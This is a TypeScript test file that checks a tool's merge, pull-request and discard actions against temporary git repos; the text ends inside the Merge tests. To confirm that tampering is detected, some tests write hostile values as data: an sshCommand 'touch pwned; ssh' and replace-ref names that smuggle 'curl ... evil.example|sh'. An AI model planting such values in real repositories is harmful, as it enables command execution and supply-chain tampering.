// Finish actions on a done item, against real temp repos: Merge (fast-forward, a clean merge,
// and every refusal), Open PR (a push to a temp bare remote, with a stub gh), Discard, and a
// restart while an action runs. No real remote or pull request is ever touched: origin names a
// GitHub URL that the repo's own `insteadOf` sends to the bare repo, and gh is a shell script.
import { createHash } from "node:crypto";
import { appendFileSync, chmodSync, cpSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, realpathSync, renameSync, rmSync, statSync, symlinkSync, utimesSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname as dirnameOf, join } from "node:path";
import { deflateSync } from "node:zlib";
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it } from "vitest";
import { manualClock } from "../../kernel/clock/index.js";
import { createGit, MERGE_BASE_GIT_VERSION, type Git } from "../../kernel/git/index.js";
import { gitAtLeast } from "../../kernel/git/testing/installed-git.js";
import { createProcessRunner } from "../../kernel/process/index.js";
import { WorkflowRecordSchema, type FinishAction, type HostId, type ItemEventBody, type ItemId, type RepoId, type StepId, type StoredItem } from "../../kernel/schemas/index.js";
import type { RemovedRepo, Repo } from "../config/index.js";
import { protectedSet, sharedGitSettings } from "../integrity/index.js";
import { ItemStore } from "../items/index.js";
import { commitItem, createWorktree, mergeItem, originPushUrl, pushItem, stageItem, worktreePath } from "../worktrees/index.js";
import { createFinisher, type FinishDeps } from "./finish.js";
import { digestOf, steeringEntries, type SteeringEntry } from "./protect.js";

const SLOW = { timeout: 30_000 };
const HOST = "host_0190a000-0000-7000-8000-000000000001" as HostId;
const ORIGIN = "https://github.com/acme/orders-api.git";
const PR_URL = "https://github.com/acme/orders-api/pull/7";

let root: string;
let repo: Repo;
let home: string;
let bare: string;
let ghDir: string;
let git: Git;
let store: ItemStore;

const WORKFLOW = WorkflowRecordSchema.parse({
  schemaVersion: 4,
  ref: "orders-api/quick-fix",
  id: "quick-fix",
  source: { kind: "repo", repoId: "orders-api", file: ".tokama/workflows/quick-fix.yaml" },
  name: "Quick fix",
  uses: { repos: { picked: "edit", named: [] }, connections: [] },
  start: { needs: ["text", "repo"], askBeforeCloud: false, notify: false },
  steps: [
    { id: "build", name: "build", agentId: "builder", instructions: { text: "Build." }, doneWhen: "agent finishes", ifFailed: { action: "ask" }, maxAttempts: 1, data: "repo-and-diff", sees: [], connections: [] },
  ],
  finish: ["commit"],
});

/** Plain git for fixtures and assertions; the developer's own config is not read. Resolves to stdout, trimmed. */
const tryGit = (cwd: string, ...args: string[]) => tryGitAt(root, cwd, ...args);
async function tryGitAt(homeDir: string, cwd: string, ...args: string[]): Promise<{ code: number | null; out: string; error: string }> {
  const out: string[] = [];
  const error: string[] = [];
  const runner = createProcessRunner({ parentEnv: { PATH: process.env["PATH"], HOME: homeDir } });
  const result = await runner.run({
    command: { argv: ["git", "-c", "user.name=Test", "-c", "user.email=test@example.com", "-c", "commit.gpgsign=false", ...args] },
    cwd,
    env: { GIT_CONFIG_GLOBAL: "/dev/null", GIT_CONFIG_NOSYSTEM: "1" },
    stdout: { onLine: (line) => out.push(line) },
    stderr: { onLine: (line) => error.push(line) },
  });
  return { code: result.kind === "finished" ? result.exitCode : null, out: out.join("\n").trim(), error: error.join("\n") };
}
async function plain(cwd: string, ...args: string[]): Promise<string> {
  const run = await tryGit(cwd, ...args);
  if (run.code !== 0) throw new Error(`git ${args.join(" ")}: ${run.error}`);
  return run.out;
}

/** Writes a blob into the repo's object store and returns its id. */
async function storedBlob(name: string): Promise<string> {
  const file = join(root, name);
  writeFileSync(file, `${name}\n`);
  return plain(repo.path, "hash-object", "-w", file);
}

const STUB_GH = `#!/bin/sh
dir=$(dirname "$0")
{ printf 'cwd=%s\\n' "$(pwd)"; for arg in "$@"; do printf '%s\\n' "$arg"; done; printf -- '--\\n'; } >> "$dir/calls.log"
mode=$(cat "$dir/mode" 2>/dev/null)
case "$1" in
  --version) echo "gh version 2.105.0"; exit 0 ;;
  auth) [ "$mode" = "logged-out" ] && { echo "not logged in" >&2; exit 1; }; exit 0 ;;
  api)
    case "$*" in
      *"/pulls/7 "*)
        case "$mode" in
          pr-open) echo "open false"; exit 0 ;;
          pr-closed) echo "closed false"; exit 0 ;;
          pr-merged) echo "closed true"; exit 0 ;;
          pr-offline) echo "error connecting to api.github.com" >&2; exit 1 ;;
        esac
        echo "gh: To get started with GitHub CLI, please run: gh auth login" >&2; exit 4 ;;
      *"--method POST"*)
        if [ "$mode" = "exists" ]; then echo '{"message":"Validation Failed"}'; echo "gh: Validation Failed (HTTP 422)" >&2; exit 1; fi
        if [ "$mode" = "logged-out" ]; then echo "gh: To get started with GitHub CLI, please run: gh auth login" >&2; exit 4; fi
        echo "${PR_URL}"; exit 0 ;;
      *"--method GET"*)
        [ "$mode" = "exists" ] && echo "https://github.com/acme/orders-api/pull/3"; exit 0 ;;
    esac ;;
esac
exit 1
`;

const ghCalls = () => (existsSync(join(ghDir, "calls.log")) ? readFileSync(join(ghDir, "calls.log"), "utf8") : "");
const ghMode = (mode: string) => writeFileSync(join(ghDir, "mode"), mode);

// The repo and the empty bare remote every test starts from are made once per file and copied: the
// git processes of a fresh repo cost more than the files. Git refreshes the copied index on first use.
let seedRoot: string;

beforeAll(async () => {
  seedRoot = realpathSync(mkdtempSync(join(tmpdir(), "pr-55-finish-seed-")));
  const path = join(seedRoot, "orders-api");
  mkdirSync(path);
  writeFileSync(join(path, "greeting.txt"), "helo world\n");
  writeFileSync(join(path, "notes.txt"), "one\n");
  const seedGit = async (cwd: string, ...args: string[]) => {
    const run = await tryGitAt(seedRoot, cwd, ...args);
    if (run.code !== 0) throw new Error(`git ${args.join(" ")}: ${run.error}`);
  };
  await seedGit(path, "init", "-q", "-b", "main");
  await seedGit(path, "add", "-A");
  await seedGit(path, "commit", "-q", "-m", "seed");
  await seedGit(path, "config", "user.name", "Test");
  await seedGit(path, "config", "user.email", "test@example.com");
  await seedGit(seedRoot, "init", "-q", "--bare", join(seedRoot, "remote.git"));
  await seedGit(path, "remote", "add", "origin", ORIGIN);
}, SLOW.timeout);

afterAll(() => rmSync(seedRoot, { recursive: true, force: true }));

beforeEach(async () => {
  root = realpathSync(mkdtempSync(join(tmpdir(), "pr-55-finish-")));
  const path = join(root, "orders-api");
  home = join(root, "home");
  bare = join(root, "remote.git");
  ghDir = join(root, "gh");
  mkdirSync(ghDir);
  writeFileSync(join(ghDir, "gh"), STUB_GH);
  chmodSync(join(ghDir, "gh"), 0o755);
  cpSync(join(seedRoot, "orders-api"), path, { recursive: true });
  cpSync(join(seedRoot, "remote.git"), bare, { recursive: true });
  // The one setting that holds an absolute path of this test.
  await plain(path, "config", `url.${bare}.insteadOf`, ORIGIN);
  repo = { id: "orders-api" as RepoId, path, baseBranch: "main", worktreeFolder: ".tokama/wt", checks: [] };
  git = createGit({ runner: createProcessRunner() });
  store = ItemStore.open({ home, hostId: HOST }).store;
});

afterEach(() => rmSync(root, { recursive: true, force: true }));

/** The events of a step whose agent passed with this headline. */
const builderSaid = (stepId: StepId, headline: string): ItemEventBody[] => [
  { type: "step_started", stepId },
  { type: "attempt_started", stepId, attempt: 1 },
  { type: "attempt_ended", stepId, attempt: 1, result: "passed", delta: { files: 1 }, said: { source: "headline", headline, points: [], morePoints: 0, bodyBytes: 0 } },
  { type: "step_ended", stepId, result: "passed" },
];

/** A done item whose agent wrote `files` in its worktree, committed by Tokama as the run loop does. */
async function doneItem(files: Record<string, string> = { "greeting.txt": "hello world\n" }, workflow = WORKFLOW, olderEntries: SteeringEntry[] = [], headline?: string): Promise<StoredItem> {
  const created = store.create({ workflow, title: "Fix the greeting typo", text: "Fix the greeting", repoIds: [repo.id] });
  if (!created.ok) throw new Error(created.error.message);
  const id = created.value.id;
  const worktree = await createWorktree(git, repo, id);
  if (!worktree.ok) throw new Error(worktree.error.message);
  const path = worktreePath(repo.path, worktree.value);
  for (const [file, text] of Object.entries(files)) writeFileSync(join(path, file), text);
  const tree = await stageItem(git, path, worktree.value.baseCommit);
  if (!tree.ok) throw new Error(tree.error.message);
  const commit = await commitItem(git, path, worktree.value, { id, title: "Fix the greeting typo", text: "Fix the greeting typo", tree: tree.value });
  if (!commit.ok) throw new Error(commit.error.message);
  const pushUrl = await originPushUrl(git, repo.path);
  const { branch, folder, baseCommit } = worktree.value;
  // The steering baseline, as the run loop writes it at Start.
  const set = await protectedSet(git, { worktreePath: path, branch: worktree.value.branch });
  if (!set.ok) throw new Error(set.error.message);
  const hashes = await set.value.hash();
  if (!hashes.ok) throw new Error(hashes.error.message);
  // An older engine also hashed the worktree's pattern files and `.tokama/`; its baselines hold those entries.
  const entries = [...steeringEntries(hashes.value, worktree.value.branch), ...olderEntries].sort((a, b) => (a.key < b.key ? -1 : a.key > b.key ? 1 : 0));
  writeFileSync(join(store.itemDir(id), "baseline.json"), `${JSON.stringify(entries)}\n`);
  const settings = await sharedGitSettings(git, repo.path);
  if (settings.ok) writeFileSync(join(store.itemDir(id), "baseline-git.json"), `${JSON.stringify(settings.value)}\n`);
  const ended = store.append(id, [
    { type: "worktree_added", repoId: repo.id, branch, dir: folder, baseCommit, ...(pushUrl.ok && pushUrl.value !== undefined && { pushUrl: pushUrl.value }) },
    { type: "baseline_recorded", repoId: repo.id, protectedDigest: digestOf(entries) },
    ...(headline === undefined ? [] : builderSaid(workflow.steps[0]!.id, headline)),
    { type: "item_ended", outcome: "done", detail: "Committed.", commits: [{ repoId: repo.id, commit: commit.value }] },
  ]);
  if (!ended.ok) throw new Error(ended.error.message);
  return ended.value;
}

/** No step runs on the repo in these tests, so a write needs no ledger. */
const plainWrite: FinishDeps["aroundRefs"] = (_repoPath, _refs, write) => write();

function finisher(extra: Partial<FinishDeps> = {}) {
  return createFinisher({ store, git, runner: createProcessRunner(), repo: (id) => (id === repo.id ? repo : undefined), ghCommand: [join(ghDir, "gh")], aroundRefs: plainWrite, ...extra });
}

/** Starts the action and waits for its result. */
async function run(item: StoredItem, action: FinishAction, deps: Partial<FinishDeps> = {}): Promise<StoredItem> {
  const finish = finisher(deps);
  const started = finish.start(item.id, action);
  if (!started.ok) throw new Error(`${started.error.code}: ${started.error.message}`);
  await finish.settled(item.id);
  return store.get(item.id)!;
}

const commitOf = (item: StoredItem) => item.outcome!.commits![0]!.commit;
const wtPath = (item: StoredItem) => join(repo.path, ...item.worktrees[0]!.dir.split("/"));
const branchExists = async (branch: string) => (await tryGit(repo.path, "rev-parse", "--verify", "-q", `refs/heads/${branch}`)).code === 0;
const lastEvents = (item: StoredItem, n: number) =>
  readFileSync(join(home, "items", item.id, "events.jsonl"), "utf8")
    .trim()
    .split("\n")
    .slice(-n)
    .map((line) => JSON.parse(line) as { type: string });

const OLDER_GIT_REFUSAL = "Your git is older than 2.40, which Tokama needs to check a merge of a main that moved on. Merge it yourself, or open a pull request.";

/**
 * Below git 2.40 Finish refuses to merge a base branch that moved on, before it reads an object. On such a
 * git this checks that refusal and returns true, and the test ends there. A merge of a base that did not move
 * is a fast-forward and works on every git.
 */
function refusedOnOlderGit(done: StoredItem): boolean {
  if (gitAtLeast(MERGE_BASE_GIT_VERSION)) return false;
  expect(done.finish?.failed?.detail).toBe(OLDER_GIT_REFUSAL);
  expect(done.finish?.failed?.reason).toBeUndefined();
  expect(done.finish?.merged).toBeUndefined();
  return true;
}

describe("Merge", () => {
  it("fast-forwards the base branch to the item's commit, then removes the worktree and branch", SLOW, async () => {
    const item = await doneItem();
    const done = await run(item, "merge");
    expect(done.finish).toMatchObject({ merged: { baseBranch: "main", commit: commitOf(item) }, worktreeRemoved: true });
    expect(done.finish?.running).toBeUndefined();
    expect(done.finish?.at).toBeGreaterThanOrEqual(done.outcome!.at);
    expect(await plain(repo.path, "rev-parse", "main")).toBe(commitOf(item));
    expect(readFileSync(join(repo.path, "greeting.txt"), "utf8")).toBe("hello world\n");
    expect(existsSync(wtPath(item))).toBe(false);
    expect(await branchExists(item.worktrees[0]!.branch)).toBe(false);
    expect(lastEvents(done, 2).map((e) => e.type)).toEqual(["finish_started", "merged"]);
  });

  it("makes a merge commit when the base branch moved on without conflicts", SLOW, async () => {
    const item = await doneItem();
    writeFileSync(join(repo.path, "notes.txt"), "two\n");
    await plain(repo.path, "commit", "-q", "-am", "notes on main");
    const before = await plain(repo.path, "rev-parse", "main");
    const done = await run(item, "merge");
    if (refusedOnOlderGit(done)) return expect(await plain(repo.path, "rev-parse", "main")).toBe(before);
    const merge = await plain(repo.path, "rev-parse", "main");
    expect(done.finish?.merged?.commit).toBe(merge);
    expect((await plain(repo.path, "rev-list", "--parents", "-n", "1", merge)).split(" ").slice(1)).toEqual([before, commitOf(item)]);
    expect(await plain(repo.path, "log", "-1", "--format=%B", merge)).toContain(`Tokama-Item: ${item.id}`);
    expect(readFileSync(join(repo.path, "greeting.txt"), "utf8")).toBe("hello world\n");
    expect(readFileSync(join(repo.path, "notes.txt"), "utf8")).toBe("two\n");
    expect(await plain(repo.path, "status", "--porcelain")).toBe("");
    expect(done.finish?.worktreeRemoved).toBe(true);
  });

  it("gives the merge commit the builder's headline as its subject, not the cut task text", SLOW, async () => {
    const item = await doneItem(undefined, undefined, undefined, "Fix the typo in the greeting and add a test for it");
    writeFileSync(join(repo.path, "notes.txt"), "two\n");
    await plain(repo.path, "commit", "-q", "-am", "notes on main");
    const main = await plain(repo.path, "rev-parse", "main");
    const done = await run(item, "merge");
    if (refusedOnOlderGit(done)) {
      expect(await plain(repo.path, "rev-parse", "main")).toBe(main);
      expect(await plain(repo.path, "status", "--porcelain")).toBe("");
      return expect(existsSync(wtPath(item))).toBe(true);
    }
    expect(await plain(repo.path, "log", "-1", "--format=%s", done.finish!.merged!.commit)).toBe(`Merge ${item.worktrees[0]!.branch}: Fix the typo in the greeting and add a test for it`);
  });

  it("refuses a checkout with uncommitted changes and leaves it untouched", SLOW, async () => {
    const item = await doneItem();
    writeFileSync(join(repo.path, "notes.txt"), "mine, not committed\n");
    const done = await run(item, "merge");
    expect(done.finish?.failed).toMatchObject({ action: "merge" });
    expect(done.finish?.failed?.detail).toMatch(/uncommitted changes \(notes\.txt\).*never stashes/);
    expect(done.finish?.failed?.reason).toBe("dirty_checkout");
    expect(readFileSync(join(repo.path, "notes.txt"), "utf8")).toBe("mine, not committed\n");
    expect(await plain(repo.path, "rev-parse", "main")).toBe(item.worktrees[0]!.baseCommit);
    expect(await plain(repo.path, "stash", "list")).toBe("");
    expect(existsSync(wtPath(item))).toBe(true);
    expect(done.finish?.worktreeRemoved).toBe(false);
  });

  it("refuses a checkout on another branch and does not switch it", SLOW, async () => {
    const item = await doneItem();
    await plain(repo.path, "switch", "-q", "-c", "feature");
    const done = await run(item, "merge");
    expect(done.finish?.failed?.detail).toBe("Your checkout is on feature, not main. Switch it to main, then merge again. Tokama does not switch branches for you.");
    expect(done.finish?.failed?.reason).toBe("other_branch");
    expect(await plain(repo.path, "branch", "--show-current")).toBe("feature");
    expect(await plain(repo.path, "rev-parse", "main")).toBe(item.worktrees[0]!.baseCommit);
  });

  it("refuses a conflict, names the files, and changes nothing", SLOW, async () => {
    const item = await doneItem();
    writeFileSync(join(repo.path, "greeting.txt"), "hi world\n");
    await plain(repo.path, "commit", "-q", "-am", "conflicting greeting");
    const before = await plain(repo.path, "rev-parse", "main");
    const done = await run(item, "merge");
    if (!refusedOnOlderGit(done)) {
      expect(done.finish?.failed?.detail).toMatch(/^The branch conflicts with main in greeting\.txt\./);
      expect(done.finish?.failed?.reason).toBe("conflict");
    }
    expect(await plain(repo.path, "rev-parse", "main")).toBe(before);
    expect(await plain(repo.path, "status", "--porcelain")).toBe("");
    expect(existsSync(join(repo.path, ".git", "MERGE_HEAD"))).toBe(false);
  });

  it("refuses when an untracked file in the checkout would be overwritten", SLOW, async () => {
    const item = await doneItem({ "greeting.txt": "hello world\n", "new.txt": "from the agent\n" });
    writeFileSync(join(repo.path, "new.txt"), "my own file\n");
    const done = await run(item, "merge");
    expect(done.finish?.failed?.detail).toMatch(/untracked or ignored files where the merge writes \(new\.txt\)/);
    expect(done.finish?.failed?.detail).not.toContain(root);
    expect(readFileSync(join(repo.path, "new.txt"), "utf8")).toBe("my own file\n");
    expect(await plain(repo.path, "rev-parse", "main")).toBe(item.worktrees[0]!.baseCommit);
  });

  it("refuses when an ignored file in the checkout would be overwritten", SLOW, async () => {
    const item = await doneItem({ "greeting.txt": "hello world\n", ".env": "FROM_THE_AGENT=1\n" });
    // Ignored in the engineer's checkout only (an uncommitted .gitignore): git's fast-forward would replace it.
    writeFileSync(join(repo.path, ".gitignore"), ".gitignore\n.env\n");
    writeFileSync(join(repo.path, ".env"), "SECRET=mine\n");
    expect(await plain(repo.path, "status", "--porcelain")).toBe("");
    const done = await run(item, "merge");
    expect(done.finish?.failed?.detail).toBe("Your checkout has untracked or ignored files where the merge writes (.env). Move them away, then merge again; Tokama never overwrites them.");
    expect(readFileSync(join(repo.path, ".env"), "utf8")).toBe("SECRET=mine\n");
    expect(done.finish?.failed?.reason).toBe("files_in_the_way");
    expect(await plain(repo.path, "rev-parse", "main")).toBe(item.worktrees[0]!.baseCommit);
  });

  it("merges an item whose baseline an older engine wrote with worktree and .tokama entries", SLOW, async () => {
    const older = [
      { area: "worktree", path: ".gitattributes", category: "git", hash: "sha256:aa", key: "worktree:.gitattributes" },
      { area: "repo", path: ".tokama/agents/builder.md", category: "tokama", hash: "sha256:bb", key: "repo:.tokama/agents/builder.md" },
    ] as SteeringEntry[];
    const item = await doneItem(undefined, WORKFLOW, older);
    const done = await run(item, "merge");
    expect(done.finish?.failed).toBeUndefined();
    expect(done.finish?.merged).toBeDefined();
  });

  it("refuses a merge or a push when the repo's git config or hooks changed after Start; Discard still runs", SLOW, async () => {
    const item = await doneItem();
    writeFileSync(join(repo.path, ".git", "hooks", "post-merge"), "#!/bin/sh\necho hi\n");
    const merge = await run(item, "merge");
    expect(merge.finish?.failed).toMatchObject({ action: "merge", reason: "steering_changed", changes: [{ what: "hook post-merge added", after: "#!/bin/sh echo hi" }] });
    rmSync(join(repo.path, ".git", "hooks", "post-merge"));
    await plain(repo.path, "config", "core.sshCommand", "touch pwned; ssh");
    const push = await run(merge, "pull_request");
    // Each setting by name, with its value as text.
    expect(push.finish?.failed).toMatchObject({ action: "pull_request", reason: "steering_changed", changes: [{ what: "setting core.sshcommand", after: "touch pwned; ssh" }] });
    expect(push.finish?.failed?.changes?.[0]?.before).toBeUndefined();
    expect(await plain(bare, "for-each-ref", "refs/heads/")).toBe("");
    expect((await run(push, "discard")).finish?.worktreeRemoved).toBe(true);
  });

  it("I made this change: the listed changes become the item's baseline, and Merge works again", SLOW, async () => {
    const item = await doneItem();
    await plain(repo.path, "config", "core.autocrlf", "input");
    writeFileSync(join(repo.path, ".git", "hooks", "pre-commit"), "#!/bin/sh\nexit 0\n");
    const refused = await run(item, "merge");
    expect(refused.finish?.failed?.changes).toEqual([{ what: "setting core.autocrlf", after: "input" }, { what: "hook pre-commit added", after: "#!/bin/sh exit 0" }]);
    // Something else changes after the list was shown: the engineer has not seen it.
    await plain(repo.path, "config", "core.autocrlf", "true");
    expect(await finisher().acceptGitChanges(item.id)).toMatchObject({ ok: false, error: { code: "stale_decision" } });
    await plain(repo.path, "config", "core.autocrlf", "input");
    expect(await finisher().acceptGitChanges(item.id)).toEqual({ ok: true, value: null });
    const accepted = store.get(item.id)!;
    expect(accepted.finish?.failed).toBeUndefined();
    expect(lastEvents(accepted, 1)).toMatchObject([{ type: "git_changes_accepted", repoId: "orders-api" }]);
    // Nothing beside the log is rewritten: the new baseline is a new file.
    expect(existsSync(join(store.itemDir(item.id), `baseline-${accepted.worktrees[0]!.protectedDigest}.json`))).toBe(true);
    const merged = await run(accepted, "merge");
    expect(merged.finish?.merged?.commit).toBe(commitOf(item));
    // A new change after that is listed against the new baseline.
    const other = await doneItem({ "notes.txt": "two\n" });
    expect(await finisher().acceptGitChanges(other.id)).toMatchObject({ ok: false, error: { code: "invalid_state" } });
  });

  it("lists a replace ref (loose or packed), new grafts and changed alternates as one named change each, and I made these changes clears them", SLOW, async () => {
    // The alternates file exists at Start; the step changes it.
    mkdirSync(join(repo.path, ".git", "objects", "info"), { recursive: true });
    writeFileSync(join(repo.path, ".git", "objects", "info", "alternates"), "/srv/old/objects\n");
    const item = await doneItem();
    const base = item.worktrees[0]!.baseCommit;
    const forged = await storedBlob("forged.txt");
    const real = await storedBlob("real.txt");
    await plain(repo.path, "replace", real, forged);
    writeFileSync(join(repo.path, ".git", "info", "grafts"), `${base}\n`);
    writeFileSync(join(repo.path, ".git", "objects", "info", "alternates"), "/srv/new/objects\n");
    const loose = await run(item, "merge");
    const named = (changes: readonly { what: string }[] | undefined) => (changes ?? []).map((c) => c.what).sort();
    expect(loose.finish?.failed).toMatchObject({ reason: "steering_changed", detail: expect.stringContaining("git config, hooks or object redirects") });
    expect(named(loose.finish?.failed?.changes)).toEqual([
      `replace ref ${real.slice(0, 12)} added · remove it with: git replace -d ${real}`,
      "info/grafts added",
      "objects/info/alternates modified",
    ].sort());
    // The same ref after `git pack-refs --all` is still one change, not a new one.
    await plain(repo.path, "pack-refs", "--all");
    expect(named((await run(item, "merge")).finish?.failed?.changes)).toHaveLength(3);
    expect(await finisher().acceptGitChanges(item.id)).toEqual({ ok: true, value: null });
    const merged = await run(store.get(item.id)!, "merge");
    expect(merged.finish?.failed).toBeUndefined();
    expect(merged.finish?.merged).toBeDefined();
  });

  it("a replace ref packed before Start and removed later is listed as removed, with no command", SLOW, async () => {
    const head = await storedBlob("real.txt");
    await plain(repo.path, "replace", head, await storedBlob("forged.txt"));
    await plain(repo.path, "pack-refs", "--all");
    const item = await doneItem();
    await plain(repo.path, "replace", "-d", head);
    expect((await run(item, "merge")).finish?.failed?.changes).toEqual([{ what: `replace ref ${head.slice(0, 12)} removed`, before: expect.any(String) }]);
  });

  it("the same replace ref name pointed at another object is listed as modified, with both objects", SLOW, async () => {
    const real = await storedBlob("real.txt");
    const forged = await storedBlob("forged.txt");
    const later = await storedBlob("later.txt");
    await plain(repo.path, "replace", real, forged);
    const item = await doneItem();
    await plain(repo.path, "replace", "-f", real, later);
    expect((await run(item, "merge")).finish?.failed?.changes).toEqual([
      { what: `replace ref ${real.slice(0, 12)} modified · remove it with: git replace -d ${real}`, before: forged.slice(0, 12), after: later.slice(0, 12) },
    ]);
  });

  it("a replace ref written by hand into packed-refs is listed", SLOW, async () => {
    const item = await doneItem();
    const real = await storedBlob("real.txt");
    const forged = await storedBlob("forged.txt");
    writeFileSync(join(repo.path, ".git", "packed-refs"), `# pack-refs with: peeled fully-peeled sorted \n${forged} refs/replace/${real}\n`);
    expect((await run(item, "merge")).finish?.failed?.changes?.map((c) => c.what)).toEqual([`replace ref ${real.slice(0, 12)} added · remove it with: git replace -d ${real}`]);
  });

  it("a ref name that is no object id is listed without a command, cut to a fixed length", SLOW, async () => {
    const item = await doneItem();
    const real = await storedBlob("real.txt");
    await plain(repo.path, "update-ref", `refs/replace/${real.slice(0, 12)};curl\${IFS}-s\${IFS}evil.example|sh`, real);
    await plain(repo.path, "update-ref", `refs/replace/${"x".repeat(250)}`, real);
    const failed = (await run(item, "merge")).finish?.failed;
    // A 250-character name must not make the refusal unrecordable (a line is at most 300 characters).
    expect(failed?.reason).toBe("steering_changed");
    const lines = failed?.changes?.map((c) => c.what) ?? [];
    expect(lines).toHaveLength(2);
    expect(lines.join("\n")).not.toContain("git replace");
    expect(lines.join("\n")).toContain("not an object id");
    expect(lines.every((line) => line.length < 150)).toBe(true);
  });

  it("a name git uses is listed as the id it redirects: upper case, a suffix, a folder, and 64 hex characters in a SHA-1 repo", SLOW, async () => {
    const item = await doneItem();
    const real = await storedBlob("real.txt");
    const forged = await storedBlob("forged.txt");
    const packed = join(repo.path, ".git", "packed-refs");
    // One name at a time, written by hand: git refuses to run with two replacements of one object.
    // A name with a character outside hex, `/`, `-`, `.` and `_` gets no command.
    for (const name of [real.toUpperCase(), `${real}-0d`, `${real}-old`, `zz/${real}`, `ab/${real}`,`${real}${"0".repeat(24)}`]) {
      writeFileSync(packed, `# pack-refs with: peeled fully-peeled sorted \n${forged} refs/replace/${name}\n`);
      // Git really honours it.
      expect(await plain(repo.path, "cat-file", "-p", real)).toBe("forged.txt");
      const changes = (await run(item, "merge")).finish?.failed?.changes ?? [];
      expect(changes).toHaveLength(1);
      const command = /[^0-9a-fA-F/._-]/.test(name) ? "list it with: git replace -l" : `remove it with: git update-ref -d refs/replace/${name}`;
      expect(changes[0]!.what).toBe(`replace ref ${real.slice(0, 12)} added (unusual name) · ${command}`);
      expect(changes[0]!.after).toBe(forged.slice(0, 12));
      // The command does remove it.
      await plain(repo.path, "update-ref", "-d", `refs/replace/${name}`);
      expect(await plain(repo.path, "cat-file", "-p", real)).toBe("real.txt");
    }
  });

  it("a name that is not safe to print gets no command and no format characters", SLOW, async () => {
    const item = await doneItem();
    const real = await storedBlob("real.txt");
    const forged = await storedBlob("forged.txt");
    writeFileSync(join(repo.path, ".git", "packed-refs"), `# pack-refs with: peeled fully-peeled sorted \n${forged} refs/replace/${real};curl|sh\n${forged} refs/replace/a‮b\n`);
    const lines = ((await run(item, "merge")).finish?.failed?.changes ?? []).map((c) => c.what);
    expect(lines).toHaveLength(2);
    expect(lines.join("\n")).not.toContain("‮");
    expect(lines.join("\n")).not.toContain("update-ref");
    expect(lines.find((l) => l.includes(real.slice(0, 12)))).toContain("list it with: git replace -l");
  });

  it("replace refs named like Object.prototype members do not break Finish", SLOW, async () => {
    const real = await storedBlob("real.txt");
    // One at Start (it goes through the baseline file), one added later.
    await plain(repo.path, "update-ref", "refs/replace/__proto__", real);
    const item = await doneItem();
    await plain(repo.path, "update-ref", "refs/replace/toString", real);
    await plain(repo.path, "update-ref", "refs/replace/constructor", real);
    const failed = (await run(item, "merge")).finish?.failed;
    expect(failed?.reason).toBe("steering_changed");
    expect(failed?.changes?.map((c) => c.what)).toEqual([
      "replace ref constructor added (not an object id; git ignores it)",
      "replace ref toString added (not an object id; git ignores it)",
    ]);
  });

  it("object redirects are listed first: 30 new hooks cannot push a replace ref out of the list", SLOW, async () => {
    const item = await doneItem();
    for (let i = 0; i < 30; i++) writeFileSync(join(repo.path, ".git", "hooks", `husky-${i}`), "#!/bin/sh\n");
    const real = await storedBlob("real.txt");
    await plain(repo.path, "replace", real, await storedBlob("forged.txt"));
    const changes = (await run(item, "merge")).finish?.failed?.changes ?? [];
    expect(changes).toHaveLength(30);
    expect(changes[0]!.what).toBe(`replace ref ${real.slice(0, 12)} added · remove it with: git replace -d ${real}`);
  });

  it("many replace refs keep the baseline small and Merge works; a change is said by count", SLOW, async () => {
    mkdirSync(join(repo.path, ".git", "refs", "replace"), { recursive: true });
    const target = await storedBlob("real.txt");
    const refFile = (i: number) => join(repo.path, ".git", "refs", "replace", createHash("sha1").update(String(i)).digest("hex"));
    for (let i = 0; i < 3000; i++) writeFileSync(refFile(i), `${target}\n`);
    const item = await doneItem();
    expect(statSync(join(store.itemDir(item.id), "baseline.json")).size).toBeLessThan(20_000);
    expect(statSync(join(store.itemDir(item.id), "baseline-git.json")).size).toBeLessThan(100_000);
    const merged = await run(item, "merge");
    expect(merged.finish?.failed).toBeUndefined();
    expect(merged.finish?.merged).toBeDefined();
    const other = await doneItem({ "notes.txt": "two\n" });
    writeFileSync(refFile(3000), `${target}\n`);
    expect((await run(other, "merge")).finish?.failed?.changes).toEqual([{ what: "replace refs changed (3001 now, 3000 at Start) · list them with: git replace -l" }]);
  });

  it("a commit-graph write and a gc after Start list nothing", SLOW, async () => {
    const item = await doneItem();
    await plain(repo.path, "commit-graph", "write", "--reachable");
    await plain(repo.path, "gc", "-q");
    const done = await run(item, "merge");
    expect(done.finish?.failed).toBeUndefined();
    expect(done.finish?.merged).toBeDefined();
  });

  it("an item without the settings kept at Start lists its changes by file", SLOW, async () => {
    const item = await doneItem();
    rmSync(join(store.itemDir(item.id), "baseline-git.json"));
    await plain(repo.path, "config", "core.autocrlf", "input");
    expect((await run(item, "merge")).finish?.failed?.changes).toEqual([{ what: "config modified" }]);
  });

  it("refuses when the item's baseline is missing or is not the one the log recorded", SLOW, async () => {
    const item = await doneItem();
    const file = join(store.itemDir(item.id), "baseline.json");
    const saved = readFileSync(file, "utf8");
    // A replaced file that matches the repo as it is now still does not count.
    writeFileSync(file, saved.replace(/"hash":"[^"]*"/, '"hash":"sha256:0"'));
    expect((await run(item, "merge")).finish?.failed?.detail).toMatch(/no readable record of the repo's git config, hooks and object redirects/);
    rmSync(file);
    expect((await run(store.get(item.id)!, "merge")).finish?.failed?.detail).toMatch(/no readable record/);
  });

  it("refuses a merge when a file the git config includes was removed after Start, and no merge happens", SLOW, async () => {
    const included = join(repo.path, ".git", "extra.inc");
    writeFileSync(included, "[alias]\n\tst = status\n");
    appendFileSync(join(repo.path, ".git", "config"), `[include]\n\tpath = ${included}\n`);
    const item = await doneItem();
    rmSync(included);
    const merge = await run(item, "merge");
    expect(merge.finish?.failed?.detail).toMatch(/Cannot read the repo's git config, hooks and object redirects/);
    expect(merge.finish?.failed?.reason).toBeUndefined();
    expect(merge.finish?.merged).toBeUndefined();
    expect(await plain(repo.path, "rev-parse", "main")).toBe(item.worktrees[0]!.baseCommit);
  });

  it("does not walk the checkout: a deep ignored folder does not block a merge", SLOW, async () => {
    const deep = join(repo.path, "build", ...Array.from({ length: 14 }, (_, i) => `d${i}`));
    mkdirSync(deep, { recursive: true });
    writeFileSync(join(deep, "out.txt"), "x\n");
    writeFileSync(join(repo.path, ".gitignore"), ".gitignore\nbuild/\n");
    const done = await run(await doneItem(), "merge");
    expect(done.finish?.failed).toBeUndefined();
    expect(done.finish?.merged?.baseBranch).toBe("main");
  });

